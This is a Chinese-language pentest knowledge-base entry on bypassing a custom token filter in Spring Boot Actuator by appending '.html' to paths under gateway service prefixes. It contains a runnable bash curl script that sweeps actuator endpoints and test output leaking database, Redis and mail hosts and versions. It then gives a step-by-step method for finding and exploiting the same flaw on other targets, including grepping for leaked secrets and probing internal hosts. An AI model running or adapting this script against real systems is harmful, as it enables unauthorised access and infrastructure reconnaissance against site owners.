# Spring Boot Actuator 追加 .html 后缀绕过自研 token 过滤器（服务前缀下的 actuator 匿名暴露）

## 适用面 / 原理
网关把各后端起在服务前缀下（本例 `/newapi/actuator`、`/usernewapi/actuator`），
自研 token 过滤器对全站统一鉴权，但放行规则里带了「静态资源后缀白名单」。
只要在路径尾部加 `.html`（**任意子路径均可**，如 `zzz_random_987.html`），
请求就不再进入 token 过滤器，直达 Spring Boot actuator。

特征指纹：普通后缀下返回的是**业务信封**而不是框架 401：
```
GET /newapi/actuator/env          → HTTP 200  {"code":401,"message":"暂未登录或token已经过期"}
GET /newapi/actuator/env.html     → HTTP 200  {"status":"UP","components":{...}}
```
（自研过滤器常返回 200+code，不是 401，别看错。）

## 复现脚本
```bash
#!/bin/bash
# 用法: T=https://target bash actuator_html_suffix_bypass.sh
T="${T:?set T=https://target}"
UA="${UA:-Mozilla/5.0}"

probe(){ # $1=label $2=path
  echo "=== $1 : $2"
  curl -sk --http1.1 --max-time 20 --noproxy '*' \
    -H "User-Agent: $UA" \
    -w '\n[HTTP %{http_code} | %{size_download}B | %{content_type}]\n' \
    "$T$2"
  echo
}

# 0) 基线：同一路径正常后缀，应被 token 过滤器拦
probe baseline        /newapi/actuator/env
# 1) 核心 payload：追加 .html
probe bypass-env-html /newapi/actuator/env.html
# 2) 随机子路径 .html —— 验证是通配放行而非单点特例
probe wildcard        /newapi/actuator/zzz_random_987.html
# 3) 其它 actuator 端点同法批量
for e in health info beans metrics prometheus loggers mappings configprops; do
  probe "bypass-$e" "/newapi/actuator/$e.html"
done
# 4) 同一站点的其它服务前缀同理（用户侧往往是另一实例，泄露项不同）
probe user-side      /usernewapi/actuator/env
probe user-side-html /usernewapi/actuator/env.html
```

## 判据（四条，建议全查）
1. 基线 200 但业务体 `code=401`（或直接 401），同一路径 `.html` 变 200；
2. `.html` 响应 `Content-Type: application/json`（或
   `application/vnd.spring-boot.actuator.v3+json`），body 是
   `{"status":"UP","components":{...}}` 这类原生结构，而非 SPA 首页；
3. body 中出现：`components.db.details.host` / `schema`、
   `components.redis.details.host` / `port`、`diskSpace.details.path`、
   `components.server.details` 里的框架版本；
4. **换一个从未出现过的随机子路径再加 `.html` 仍 200** —— 说明规则是
   `/actuator/*.html`，可以横向扩到其它端点/其它服务前缀。

## 本靶实测（2026-11-10，匿名零凭据）
```
GET /newapi/actuator/env
  → 200  {"code":401,"message":"暂未登录或token已经过期"}

GET /newapi/actuator/env.html
  → 200  464B  application/json
  {"status":"UP","components":{
     "db":   {"details":{"database":"MySQL","host":"<db-host>:3306","schema":"<db>"}},
     "redis":{"details":{"version":"7.0.12","host":"<redis-cluster-host>","port":16379}},
     "diskSpace":{"details":{"path":"/opt/<app>/"}},
     "server":{"details":{"spring-boot":"3.2.1"}}}}

GET /newapi/actuator/zzz_random_987.html
  → 200  464B  与上一步完全相同的 health JSON

GET /usernewapi/actuator/env       （无 token）
  → 200  604B  额外含 mail <smtp-host>:587、Apache Tomcat/10.1.18、OpenJDK 17.0.9
```
未取得任何口令，泄露面仅限基础设施拓扑与运行时版本。

## 边界与后续
- 只有 health/env 明细 → 拓扑级信息泄露，**不要**据此宣称拿到数据库权限；
- 若 env 未脱敏，优先 grep `password` / `secret` / `key` / `token`（本例没有）；
- 内网 `host:port` 可做只读连通性/握手探测（单发、先取 banner，不要跑字典）；
- Tomcat/JDK/Spring Boot 版本用于匹配 CVE（Spring Boot 3.2.1 本身无直接 RCE）；
- 同目标 `/newapi/notice/list?id=1` 的 JDBC 连接串/表结构回显是另一条路径，
  已单独入库（KB `spring-boot-trace-jdbc-exception-leak-unauth-newapi`）。
  注意其「同输入响应随机」是多实例负载均衡所致，**不是 SQL 注入**：
  固定回显 `SELECT * FROM notice WHERE id = '1'`，参数变化不改变 SQL 文本。

## 通用化 / 换目标怎么找
1. 先找"自研过滤器"指纹：受保护接口返回 200+`{"code":401,...}` 这类业务信封；
2. 列出所有服务前缀（从 SPA 主包 grep `"/[a-z0-9]+-api"`、从 XHR 路径首段、从报错页 context-path）；
3. 对每个前缀下的 `actuator` / `druid` / `swagger-ui` / `v2/api-docs` 逐个追加静态后缀；
4. 后缀字典：`.html .htm .js .css .png .ico .woff`（本例只验证了 `.html`，其余未证）；
5. 服务前缀往往不止一个（`/newapi` 与 `/usernewapi` 是两套实例，泄露项不同），全测。

## 失败常见原因（判否前逐条排除）
- 只试 `/actuator/env.html`，单点 404 就判死 → 先试随机子路径确认规则形态；
- 请求带了 Authorization/Cookie，命中已登录分支，掩盖了绕过；
- 只试 `.json`/`.txt` → 本例白名单是 `.html`；
- nginx 把 `*.html` 当静态文件返回 404 或 SPA 首页 → 看 Content-Type/body，
  这是"绕过点不在这层"，不是"没绕过"；
- 本机代理劫持 → `--noproxy '*'`；Cloudflare 挑战页（403/HTML）与业务 401 JSON 要分开判。

## 关联条目
- `spring-boot-trace-jdbc-exception-leak-unauth-newapi`（同目标：异常栈里的 JDBC/表结构）
- `spring-boot-actuator-gateway-prefix-unauth-expose`（另一目标：actuator 经网关前缀直接暴露）
- `express-鉴权中间件路径判定绕过-大小写前缀-api-url-编码-.html`（同族手法：中间件路径判定 + .html 变体）
